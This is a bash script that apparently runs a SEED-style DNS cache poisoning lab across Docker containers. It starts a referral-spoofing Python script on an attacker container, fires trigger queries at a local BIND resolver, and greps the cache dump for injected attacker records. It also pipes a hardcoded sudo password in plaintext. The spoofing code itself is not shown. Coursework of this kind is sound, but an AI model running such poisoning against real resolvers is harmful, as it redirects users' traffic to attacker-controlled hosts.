#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c seed-attacker pkill -f attack 2>/dev/null
c seed-attacker pkill -f spoof_ 2>/dev/null
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short
printf 'dees\n' | $D docker exec -d seed-attacker python3 -u /volumes/spoof_referral.py $IFACE
sleep 3
echo "--- trigger random name"
c user-10.9.0.5 dig qwert.example.com +short
sleep 2
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker hits"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -4
echo "--- ?????????????????"
c user-10.9.0.5 dig mail.example.com +short
c seed-attacker pkill -f spoof_ 2>/dev/null
echo "=== DONE"